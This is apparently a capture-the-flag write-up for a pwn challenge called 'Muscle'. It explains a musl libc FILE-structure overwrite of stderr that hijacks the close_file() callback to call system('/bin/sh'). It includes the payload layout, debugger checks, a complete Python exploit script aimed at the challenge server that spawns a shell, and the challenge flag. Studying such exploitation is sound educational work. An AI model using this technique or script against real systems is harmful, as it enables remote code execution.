---
title: Muscle
category: pwn
---

# Muscle

- **CTF:** BackdoorCTF
- **Category:** Pwn
- **Author:** g4rud4
- **Flag:** `flag{evenintheeraofdoomfsopisjustsoso..}`

# Pwn CTF Writeup — `chall`

## 1. Challenge Overview

**Category:** Pwn  
**Target:**  `136.71.32.116:6028`  
**Binary:**  `chall`  
**Libc:** musl libc 1.2.5

**Flag:**

```
flag{evenintheeraofdoomfsopisjustsoso..}
```

## 2. Reconnaissance

Initial binary inspection:

```
file chall
checksec --file=chall
```

The binary is a 64-bit dynamically linked ELF with:

-   PIE
    
-   Full RELRO
    
-   Stack canary
    
-   NX
    
-   Debug information
    
-   Not stripped
    

The provided libc is musl libc 1.2.5.

Run locally with:

```
./libc.so ./chall
```

The program prints a banner followed by a pointer:

```
GO GO GO GO
0x...
```

This pointer is the runtime address of `puts`.

## 3. Vulnerability Analysis

The relevant `main()` logic is:

```
fgets(buffer, 0xff, stdin);
memcpy(stderr, buffer, 0x100);
```

`fgets()` reads up to 254 input bytes plus a terminating NUL byte.

The subsequent `memcpy()` copies 256 bytes into the global `stderr` FILE structure.

This provides control over the first 256 bytes of the musl `stderr` object.

The vulnerability is therefore an arbitrary FILE-structure overwrite.

## 4. Information Leak

The program leaks the address of `puts`.

From the supplied libc:

```
puts offset = 0x570cd
system offset = 0x4955a
```

Calculate the libc base:

```
libc_base = puts_leak - 0x570cd
```

Then calculate `system`:

```
system = libc_base + 0x4955a
```

This bypasses ASLR for the libc callback address.

## 5. Understanding musl FILE Cleanup

During process termination, musl invokes:

```
__stdio_exit()
    └── close_file()
```

The relevant `close_file()` logic is:

```
mov rax, [rbp+0x38]
cmp [rbp+0x28], rax
je  skip_first_callback

call qword ptr [rbp+0x48]

mov rsi, [rbp+0x8]
mov rax, [rbp+0x10]
cmp rsi, rax
je  return

call qword ptr [rbp+0x50]
```

This gives us two indirect callback opportunities.

For the first callback, we need:

```
FILE+0x28 != FILE+0x38
```

The callback address is stored at:

```
FILE+0x48
```

We also preserve the lock field at offset `0x8c`:

```
0xffffffff
```

Without preserving this value, musl may hang while attempting to acquire the corrupted FILE lock.

## 6. Exploit Payload

The payload layout is:

Offset

Value

Purpose

`0x00`

`/bin/sh\0`

Command string

`0x28`

`0`

First comparison value

`0x38`

`1`

Second comparison value

`0x48`

`system` address

Callback overwrite

`0x8c`

`0xffffffff`

Preserve lock state

Python payload construction:

```
import struct

payload = bytearray(254)

payload[:8] = b"/bin/sh\x00"

struct.pack_into("<Q", payload, 0x28, 0)
struct.pack_into("<Q", payload, 0x38, 1)
struct.pack_into("<Q", payload, 0x48, system)
struct.pack_into("<I", payload, 0x8c, 0xffffffff)

```

The first callback receives the FILE pointer in `RDI`. Since the FILE object starts with `/bin/sh`, the callback's first argument points to the command string.

## 7. Local Verification

Under GDB, the corrupted stderr structure showed:

```
stderr+0x28 = 0
stderr+0x38 = 1
stderr+0x48 = system
stderr+0x8c = 0xffffffff
```

The debugger reached:

```
call *0x48(%rbp)
```

At that point:

```
RDI = address of stderr
stderr contents = "/bin/sh"
```

This confirms the intended callback setup.

## 8. Remote Exploitation

Target:

```
136.71.32.116:6028
```

The exploit should:

1.  Connect to the remote service.
    
2.  Read the leaked `puts` address.
    
3.  Calculate libc base.
    
4.  Calculate the runtime `system` address.
    
5.  Construct and send the FILE overwrite payload.
    
6.  Interact with the resulting shell.
    

**Remote result:** 
![](https://i.ibb.co.com/sdS8X3GY/muscle.png)

## 9. Exploit Script

```python
import socket
import re
import struct
import sys
import select

HOST = "136.71.32.116"
PORT = 6028

PUTS_OFFSET   = 0x570cd
SYSTEM_OFFSET  = 0x4955a

def p64(x):
    return struct.pack("<Q", x)

s = socket.create_connection((HOST, PORT))

# Receive banner and leaked puts address
data = b""
while True:
    chunk = s.recv(4096)
    if not chunk:
        raise SystemExit("Connection closed before leak")
    data += chunk
    match = re.search(rb"0x[0-9a-fA-F]+", data)
    if match:
        break

print(data.decode(errors="replace"), end="")

puts_leak = int(match.group(), 16)
libc_base = puts_leak - PUTS_OFFSET
system = libc_base + SYSTEM_OFFSET

print(f"[+] puts leak: {hex(puts_leak)}")
print(f"[+] libc base: {hex(libc_base)}")
print(f"[+] system:    {hex(system)}")

# 254-byte fgets payload
payload = bytearray(254)
payload[:8] = b"/bin/sh\x00"
struct.pack_into("<Q", payload, 0x28, 0)
struct.pack_into("<Q", payload, 0x38, 1)
struct.pack_into("<Q", payload, 0x48, system)
struct.pack_into("<I", payload, 0x8c, 0xffffffff)

s.sendall(payload + b"\n")
print("[+] Payload sent. Interactive session follows.")

# Interactive socket <-> terminal
while True:
    ready, _, _ = select.select([s, sys.stdin], [], [])
    if s in ready:
        out = s.recv(4096)
        if not out:
            print("\n[!] Connection closed")
            break
        sys.stdout.buffer.write(out)
        sys.stdout.flush()
    if sys.stdin in ready:
        line = sys.stdin.buffer.readline()
        if not line:
            break
        s.sendall(line)
```
## 10. Conclusion

The challenge demonstrates how overwriting a libc FILE structure can redirect control flow during standard I/O cleanup.

Rather than relying on a conventional stack overflow or GOT overwrite, the exploit abuses musl's `close_file()` callback mechanism.

The key ingredients are the `stderr` overwrite, the libc address leak, and carefully preserving the FILE lock state.

**Flag:** flag{evenintheeraofdoomfsopisjustsoso..}

## LLM Usage Links
https://chatgpt.com/share/6b268655-7688-83ec-b5fb-bbecb66cde68

